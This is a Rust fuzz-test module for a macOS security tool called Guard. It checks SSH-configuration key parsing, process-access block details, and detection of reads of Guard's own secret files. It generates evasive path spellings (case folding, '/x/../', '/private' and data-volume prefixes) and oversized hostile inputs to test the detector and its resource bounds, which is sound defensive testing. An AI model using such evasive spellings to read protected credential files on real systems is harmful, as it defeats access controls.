/// The readers of what a session can write or name, on the Mac: the SSH
/// configuration whose `IdentityFile` lines name keys to protect and whose
/// includes it may point anywhere, the details of the blocks that name the
/// programs a session reached, and the paths a session gives for Guard's own
/// files.
mod session_chosen {
    use std::collections::HashMap;
    use std::time::{Duration, Instant};

    use policy::identity::{self, Account, BOUNDS, Disk};
    use policy::reach;
    use policy::tamper::{self, Act};

    use super::fuzz::{self, Rng, Target};

    const ACCOUNT: Account<'static> = Account { home: "/Users/dev", user: "dev", uid: 501 };

    fn seed_of(bytes: &[u8]) -> u64 {
        bytes.iter().fold(0xcbf2_9ce4_8422_2325, |h, b| (h ^ u64::from(*b)).wrapping_mul(0x0100_0000_01b3))
    }

    fn corpus(items: &[&[u8]]) -> Vec<Vec<u8>> {
        items.iter().map(|i| i.to_vec()).collect()
    }

    /// How long one hostile input may take: 200 ms as a release build runs
    /// it, and what a build with no optimisation makes of that.
    fn bound() -> Duration {
        if cfg!(debug_assertions) { Duration::from_secs(5) } else { Duration::from_millis(200) }
    }

    fn within<T>(what: &str, len: usize, f: impl FnOnce() -> T) -> T {
        let began = Instant::now();
        let (out, peak) = fuzz::counting::peak_during(f);
        let took = began.elapsed();
        eprintln!("hostile {what}: {len} bytes in, {} us, {peak} bytes held", took.as_micros());
        assert!(took < bound(), "{what}: took {took:?}");
        assert!(peak <= 64 * len + (1 << 20), "{what}: held {peak} bytes for {len} bytes of input");
        out
    }

    // ---- the lines of an SSH configuration ----

    /// A word a line may carry as an argument with no quote: no space, no
    /// quote, no `#`, no backslash, no `=`.
    fn a_word(rng: &mut Rng) -> String {
        let n = 1 + rng.below(12);
        (0..n).map(|_| *rng.pick(b"abcXYZ019/._-~%$")).map(char::from).collect()
    }

    #[test]
    fn an_ssh_configuration_line_is_read_as_openssh_reads_it() {
        let c = corpus(&[
            b"IdentityFile ~/.ssh/id_work",
            b"identityfile=\"~/.ssh/my key\"",
            b"Include config.d/*",
            b"Host *",
            b"  IdentityFile\t/abs/key # comment",
            b"IdentityFile \"unclosed",
            b"Include \"a b\" c",
            b"# comment",
            b"Key=val",
            b"Key = val",
            b"Key=",
            b" ",
            b"IdentityFile ~/.ssh/k\\ space",
            b"\"Identity\"File x",
        ]);
        fuzz::run(Target::new("policy-ssh-config-line", c).dict(&[b"\"", b"\\", b"#", b"=", b"IdentityFile", b"Include", b"%d", b"${HOME}"]), |bytes| {
            let text = String::from_utf8_lossy(bytes);
            for line in text.lines() {
                if let Some((keyword, _)) = identity::parse_line(line) {
                    assert!(!keyword.is_empty() && !keyword.starts_with('#') && keyword == keyword.to_ascii_lowercase(), "{keyword:?} from {line:?}");
                }
            }
            let (ids, includes) = identity::values(&text);
            assert!(ids.len() + includes.len() <= text.len());
            for value in ids.iter().chain(includes.iter()) {
                if let Some(path) = identity::expand(value, &ACCOUNT) {
                    assert!(path.starts_with('/') && path.len() <= identity::MAX_PATH && path.split('/').all(|n| n.len() <= identity::MAX_NAME), "{path:?}");
                    assert!(!path.rsplit('/').next().is_some_and(|n| n.to_ascii_lowercase().ends_with(".pub")), "a public key: {path:?}");
                }
            }
            // A line made to say what a generator chose.
            let mut rng = Rng::new(seed_of(bytes));
            let keyword = *rng.pick(&["IdentityFile", "identityfile", "INCLUDE", "Host", "User", "k"]);
            let separator = *rng.pick(&[" ", "\t", " = ", "=", "  =  ", "\t=\t"]);
            let lead = *rng.pick(&["", "  ", "\t"]);
            let between = *rng.pick(&[" ", "\t", "  "]);
            let mut written: Vec<String> = Vec::new();
            let mut want_args: Vec<String> = Vec::new();
            for _ in 0..1 + rng.below(3) {
                let w = a_word(&mut rng);
                let (spelt, arg) = match rng.below(4) {
                    0 => (format!("\"{w} {w}\""), format!("{w} {w}")),
                    1 => (format!("'{w}'"), w),
                    _ => (w.clone(), w),
                };
                written.push(spelt);
                want_args.push(arg);
            }
            let mut line = format!("{lead}{keyword}{separator}{}", written.join(between));
            if rng.chance(3) {
                line.push_str(" # a comment \"with a quote");
            }
            assert_eq!(identity::parse_line(&line), Some((keyword.to_ascii_lowercase(), want_args)), "{line:?}");
        });
    }

    // ---- the keys an SSH configuration names ----

    /// A disk of files by their paths: what a reading asks of it counted.
    #[derive(Default)]
    struct Mem {
        files: HashMap<String, String>,
        keys: Vec<String>,
        reads: usize,
        lists: usize,
        asked: usize,
    }

    impl Disk for Mem {
        fn more(&mut self) -> bool {
            true
        }
        fn read(&mut self, path: &str) -> Option<String> {
            self.reads += 1;
            self.files.get(path).cloned()
        }
        fn list(&mut self, dir: &str) -> Option<Vec<String>> {
            self.lists += 1;
            let below = format!("{}/", dir.trim_end_matches('/'));
            let mut names: Vec<String> = self.files.keys().filter_map(|p| p.strip_prefix(&below).filter(|r| !r.contains('/')).map(str::to_owned)).collect();
            names.sort();
            names.truncate(identity::MAX_LISTED + 1);
            Some(names)
        }
        fn key(&mut self, path: &str, a: &Account<'_>) -> Option<Option<(u64, u64)>> {
            self.asked += 1;
            if self.keys.iter().any(|k| k == path) {
                Some(Some((1, path.len() as u64)))
            } else {
                path.starts_with(&format!("{}/", a.home)).then_some(None)
            }
        }
    }

    #[test]
    fn the_keys_an_ssh_configuration_names_are_read_within_the_bounds_and_in_its_order() {
        let c = corpus(&[
            b"IdentityFile ~/.ssh/id_work\nIdentityFile %d/.ssh/id_other\nInclude ~/.ssh/config.d/*\n",
            b"Include config\nInclude config\nInclude *\nIdentityFile ~/.ssh/a\n",
            b"Include /etc/ssh/ssh_config.d/*.conf\nInclude /Users/dev/.ssh/*/*/*\nIdentityFile ${HOME}/k\n",
            b"IdentityFile none\nIdentityFile ~/.ssh/x.pub\nIdentityFile ~other/k\nIdentityFile relative\nIdentityFile %x\n",
            b"",
        ]);
        fuzz::run(Target::new("policy-ssh-config-keys", c), |bytes| {
            let text = String::from_utf8_lossy(bytes).into_owned();
            // The input split three ways: the account's own file, one it includes
            // and one of the system's.
            let lines: Vec<&str> = text.lines().collect();
            let third = lines.len() / 3;
            let mut disk = Mem::default();
            disk.files.insert("/Users/dev/.ssh/config".into(), lines[..third].join("\n"));
            disk.files.insert("/Users/dev/.ssh/config.d/a".into(), lines[third..2 * third].join("\n"));
            disk.files.insert("/etc/ssh/ssh_config".into(), lines[2 * third..].join("\n"));
            for n in 0..40 {
                disk.files.insert(format!("/Users/dev/.ssh/config.d/n{n}"), "Include config.d/*\nIdentityFile ~/.ssh/n\n".into());
            }
            disk.keys = vec!["/Users/dev/.ssh/id_work".into(), "/Users/dev/.ssh/a".into()];
            let reading = identity::read_keys(&ACCOUNT, &mut disk, &mut HashMap::new(), BOUNDS);
            assert!(disk.reads <= BOUNDS.files && disk.lists <= BOUNDS.listings && disk.asked <= BOUNDS.values, "{} reads, {} listings, {} keys asked", disk.reads, disk.lists, disk.asked);
            assert!(reading.keys.len() <= BOUNDS.keys, "{} keys", reading.keys.len());
            assert!(reading.keys.iter().all(|(p, _)| p.starts_with('/') && p.len() <= identity::MAX_PATH), "{:?}", reading.keys);
            let mut seen = std::collections::HashSet::new();
            assert!(reading.keys.iter().all(|(p, _)| seen.insert(p.clone())), "a key twice: {:?}", reading.keys);

            // A configuration made of keys a generator chose: each named once,
            // in the order it first appears, where the account's folder holds or
            // may hold it, and the names no one file has left out.
            let mut rng = Rng::new(seed_of(bytes));
            let names: Vec<String> = (0..1 + rng.below(12)).map(|_| format!("k{}", rng.below(8))).collect();
            let mut config = String::new();
            let mut want: Vec<String> = Vec::new();
            for n in &names {
                let (spelling, path) = match rng.below(8) {
                    0 => (format!("~/.ssh/{n}"), Some(format!("/Users/dev/.ssh/{n}"))),
                    1 => (format!("%d/.ssh/{n}"), Some(format!("/Users/dev/.ssh/{n}"))),
                    2 => (format!("${{HOME}}/.ssh/{n}"), Some(format!("/Users/dev/.ssh/{n}"))),
                    3 => (format!("/Users/dev/.ssh/{n}"), Some(format!("/Users/dev/.ssh/{n}"))),
                    4 => (format!("~/.ssh/{n}.pub"), None),
                    5 => ("none".to_owned(), None),
                    6 => (format!("~other/{n}"), None),
                    _ => (format!("relative/{n}"), None),
                };
                config.push_str(&format!("IdentityFile {spelling}\n"));
                if let Some(p) = path.filter(|p| !want.contains(p)) {
                    want.push(p);
                }
            }
            let mut disk = Mem::default();
            disk.files.insert("/Users/dev/.ssh/config".into(), config.clone());
            let reading = identity::read_keys(&ACCOUNT, &mut disk, &mut HashMap::new(), BOUNDS);
            let got: Vec<String> = reading.keys.iter().map(|(p, _)| p.clone()).collect();
            assert_eq!(got, want, "{config}");
            assert_eq!(reading.cut, None);
        });
    }

    /// An include is read where it comes: of a configuration that includes
    /// more files than wait to be read, the first are read, in order, and
    /// the rest left out, said.
    #[test]
    fn the_first_files_a_configuration_includes_are_read_and_the_rest_left_out_said() {
        let mut disk = Mem::default();
        let includes: String = (0..300).map(|i| format!("Include /Users/dev/inc/f{i}\n")).collect();
        disk.files.insert("/Users/dev/.ssh/config".into(), includes);
        for i in 0..300 {
            disk.files.insert(format!("/Users/dev/inc/f{i}"), format!("IdentityFile ~/.ssh/key{i}\n"));
        }
        let reading = identity::read_keys(&ACCOUNT, &mut disk, &mut HashMap::new(), BOUNDS);
        // The account's own file and then each include in order, as many as the files read allow.
        let want: Vec<String> = (0..BOUNDS.files - 1).map(|i| format!("/Users/dev/.ssh/key{i}")).collect();
        assert_eq!(reading.keys.iter().map(|(p, _)| p.clone()).collect::<Vec<_>>(), want);
        assert_eq!(reading.cut, Some("more configuration files than are read"));
        assert_eq!(disk.reads, BOUNDS.files);
        // With fewer files read than may wait, what is left out is said as that.
        let few = identity::Bounds { files: 1000, keys: 1000, ..BOUNDS };
        let mut disk = Mem { files: disk.files, ..Mem::default() };
        let reading = identity::read_keys(&ACCOUNT, &mut disk, &mut HashMap::new(), few);
        assert_eq!(reading.cut, Some("more files included than wait to be read"));
        assert_eq!(disk.reads, 1 + few.pending, "the account's own file, then as many as wait: the system's own file waited too");
        let named: Vec<String> = reading.keys.iter().map(|(p, _)| p.clone()).take(3).collect();
        assert_eq!(named, ["/Users/dev/.ssh/key0", "/Users/dev/.ssh/key1", "/Users/dev/.ssh/key2"]);
        // As many includes as there is room for are not too many.
        let exactly: String = (0..few.pending - 1).map(|i| format!("Include /Users/dev/inc/f{i}\n")).collect();
        let mut disk = Mem { files: disk.files, ..Mem::default() };
        disk.files.insert("/Users/dev/.ssh/config".into(), exactly);
        let reading = identity::read_keys(&ACCOUNT, &mut disk, &mut HashMap::new(), few);
        assert_eq!((reading.cut, reading.keys.len()), (None, few.pending - 1));
    }

    // ---- the details of a block of the rule for another process ----

    #[test]
    fn a_blocks_detail_is_read_back_and_what_it_repeats_is_one_clean_line() {
        let args = |a: &[&str]| a.iter().map(|s| s.to_string()).collect::<Vec<_>>();
        let c: Vec<Vec<u8>> = [
            reach::detail(reach::Route::TaskPort, 1),
            reach::detail(reach::Route::ReadPort, 40),
            reach::detail_of(&args(&["read_port", "5", "/bin/ps", "/usr/bin/top"])).unwrap(),
            "task_port 3\u{1f}/bin/ps\u{1f}/a\u{1b}b".to_owned(),
            "x".to_owned(),
        ]
        .iter()
        .map(|d| d.clone().into_bytes())
        .collect();
        fuzz::run(Target::new("policy-reach-detail", c).dict(&["\u{1f}".as_bytes(), b"read_port", b"task_port", b" 4096", b" 1", "\u{202e}".as_bytes()]), |bytes| {
            let text = String::from_utf8_lossy(bytes);
            let clean = |e: &str| !e.is_empty() && e.len() <= 200 && !e.chars().any(|c| c.is_control() || matches!(c, '\u{200b}'..='\u{200f}' | '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}'));
            if let Some((route, asked)) = reach::parse_detail(&text) {
                assert!((1..=reach::MANY).contains(&asked), "{asked}");
                assert_eq!(reach::parse_detail(&reach::detail(route, asked)), Some((route, asked)));
            }
            let examples = reach::examples_of(&text);
            assert!(examples.len() <= reach::EXAMPLES && examples.iter().all(|e| clean(e)), "{examples:?}");
            // Arguments split from the text as a record's are: whatever is taken
            // reads back, and carries no example that is not one clean line.
            let words: Vec<String> = text.split('\n').map(str::to_owned).collect();
            if let Some(d) = reach::detail_of(&words) {
                let (route, asked) = reach::parse_detail(&d).expect("a detail made is read");
                assert_eq!(Some(route.name()), words.first().map(String::as_str));
                assert!((1..=reach::MANY).contains(&asked));
                assert!(reach::examples_of(&d).iter().all(|e| clean(e)));
            }
            // A count of one is written as none, and one past the most is not a count.
            assert_eq!(reach::parse_detail("task_port 1"), None);
            assert_eq!(reach::parse_detail(&format!("task_port {}", reach::MANY + 1)), None);
            assert_eq!(reach::parse_detail(&format!("task_port {}", reach::MANY)), Some((reach::Route::TaskPort, reach::MANY)));
            let mut rng = Rng::new(seed_of(bytes));
            let route = *rng.pick(&reach::ROUTES);
            let asked = rng.next() as u32;
            let said = reach::parse_detail(&reach::detail(route, asked));
            assert_eq!(said, Some((route, if asked < 2 { 1 } else { asked.min(reach::MANY) })));
        });
    }

    // ---- the paths a session gives for Guard's own files ----

    #[test]
    fn a_path_a_session_gives_is_judged_whatever_its_spelling() {
        let c = corpus(&[
            tamper::REGISTER.as_bytes(),
            tamper::SELFTEST_SENTINEL.as_bytes(),
            tamper::BROKER_STORE.as_bytes(),
            tamper::BROKER_KEY.as_bytes(),
            tamper::SOCKET_SLOTS.as_bytes(),
            b"/Library/Logs/Guard/decisions.jsonl",
            b"/Users/dev/project/file",
            b"",
        ]);
        fuzz::run(Target::new("policy-tamper-paths", c).dict(&[b"/../", b"//", b"/./", b"/System/Volumes/Data", b"/private", b"GUARD"]), |bytes| {
            let path = String::from_utf8_lossy(bytes);
            let path: &str = &path;
            let (strict, plain) = (tamper::read_act(&[path], true), tamper::read_act(&[path], false));
            // Guard's own files, with logs that name decoys, are the secret ones; the logs only
            // while they hold decoys.
            assert_eq!(tamper::secret(path), strict == Act::Read, "{path:?}");
            assert!(plain != Act::Read || strict == Act::Read, "a path read without the logs and not with them: {path:?}");
            assert_eq!(tamper::read_act(&[path, "/Users/dev/other"], true), strict);
            assert_eq!(tamper::read_act(&["/Users/dev/other", path], true), strict);
            let _ = tamper::holds_guard(path);
            // The files made to be named by a spelling a generator chose: folded,
            // dotted, doubled, on the data volume, by the private name of `/var`.
            let mut rng = Rng::new(seed_of(bytes));
            let secret = *rng.pick(&[tamper::REGISTER, tamper::SELFTEST_SENTINEL, tamper::BROKER_STORE, tamper::BROKER_KEY, tamper::SOCKET_SLOTS]);
            let mut parts: Vec<&str> = secret.split('/').filter(|p| !p.is_empty()).collect();
            if secret.starts_with("/var") && rng.chance(2) {
                parts.insert(0, "private");
            }
            let mut spelt = String::new();
            for part in parts {
                spelt.push_str(rng.pick(&["/", "//", "/./", "/x/../"]));
                spelt.push_str(&part.chars().map(|c| if rng.chance(2) { c.to_ascii_uppercase() } else { c }).collect::<String>());
            }
            if secret.starts_with("/Library") && rng.chance(3) {
                spelt = format!("/System/Volumes/Data{spelt}");
            }
            assert!(tamper::secret(&spelt), "{spelt:?} is {secret}");
            assert_eq!(tamper::read_act(&[&spelt], false), Act::Read, "{spelt:?}");
            assert_eq!(tamper::read_act(&["/Users/dev/notes"], true), Act::Other);
        });
    }

    #[test]
    fn hostile_configurations_details_and_paths_are_read_within_the_bound() {
        let repeat = |unit: &str, len: usize| unit.repeat(len / unit.len().max(1) + 1)[..len].to_owned();
        let whole = 1 << 20;
        for (what, unit) in [("spaces", " "), ("one long argument", "a"), ("quotes", "\""), ("backslashes", "\\"), ("escaped quotes", "\\\"")] {
            let line = format!("IdentityFile {}", repeat(unit, whole));
            within(&format!("an SSH configuration line of {what}"), line.len(), || (identity::parse_line(&line), identity::values(&line)));
        }
        let distinct: String = (0..whole / 24).map(|n| format!("IdentityFile ~/.ssh/k{n}\n")).collect();
        for (what, text) in [
            ("one key", repeat("IdentityFile ~/.ssh/k0\n", whole)),
            ("distinct keys", distinct),
            ("includes", repeat("Include a/*\n", whole)),
            ("line feeds", repeat("\n", whole)),
            ("comments", repeat("#\n", whole)),
        ] {
            within(&format!("an SSH configuration of {what}"), text.len(), || {
                let mut disk = Mem::default();
                disk.files.insert("/Users/dev/.ssh/config".into(), text.clone());
                disk.files.insert("/Users/dev/.ssh/a/b".into(), text.clone());
                let reading = identity::read_keys(&ACCOUNT, &mut disk, &mut HashMap::new(), BOUNDS);
                assert!(reading.keys.len() <= BOUNDS.keys);
            });
        }
        // An include whose pattern has a hundred stars, over the most names a
        // folder is listed with, each the longest a name may be.
        let pattern = format!("Include g/{}b\n", "a*".repeat(100));
        within("an include of a hundred stars over 4,096 long names", pattern.len() + 4097 * 255, || {
            let mut disk = Mem::default();
            disk.files.insert("/Users/dev/.ssh/config".into(), pattern.clone());
            for n in 0..4097 {
                disk.files.insert(format!("/Users/dev/.ssh/g/{}{n:05}", "a".repeat(250)), String::new());
            }
            identity::read_keys(&ACCOUNT, &mut disk, &mut HashMap::new(), BOUNDS)
        });
        let long = format!("/{}", "a/".repeat(whole / 2));
        within("a path of 500,000 folders", long.len(), || (tamper::read_act(&[&long], true), tamper::secret(&long), tamper::holds_guard(&long)));
        let dots = "/..".repeat(whole / 3);
        within("a path of 350,000 parents", dots.len(), || (tamper::read_act(&[&dots], true), tamper::secret(&dots), tamper::holds_guard(&dots)));
        within("a path of 500,000 folders, opened", long.len(), || policy::reads::reads_secret(&long, 0));
        let slashes = "/".repeat(whole);
        within("a path of slashes", slashes.len(), || (tamper::read_act(&[&slashes], true), tamper::secret(&slashes)));
        let many: Vec<String> = (0..10_000).map(|n| format!("/Users/dev/p{n}")).collect();
        let refs: Vec<&str> = many.iter().map(String::as_str).collect();
        within("ten thousand paths", refs.iter().map(|r| r.len()).sum(), || tamper::read_act(&refs, true));
        let detail = format!("read_port 5{}", "\u{1f}/a".repeat(whole / 5));
        within("a detail of many examples", detail.len(), || (reach::parse_detail(&detail), reach::examples_of(&detail)));
        let words: Vec<String> = ["read_port".to_owned(), "9".to_owned()].into_iter().chain((0..whole / 8).map(|n| format!("/p{n}"))).collect();
        within("a detail made of many arguments", whole, || reach::detail_of(&words));
    }
}
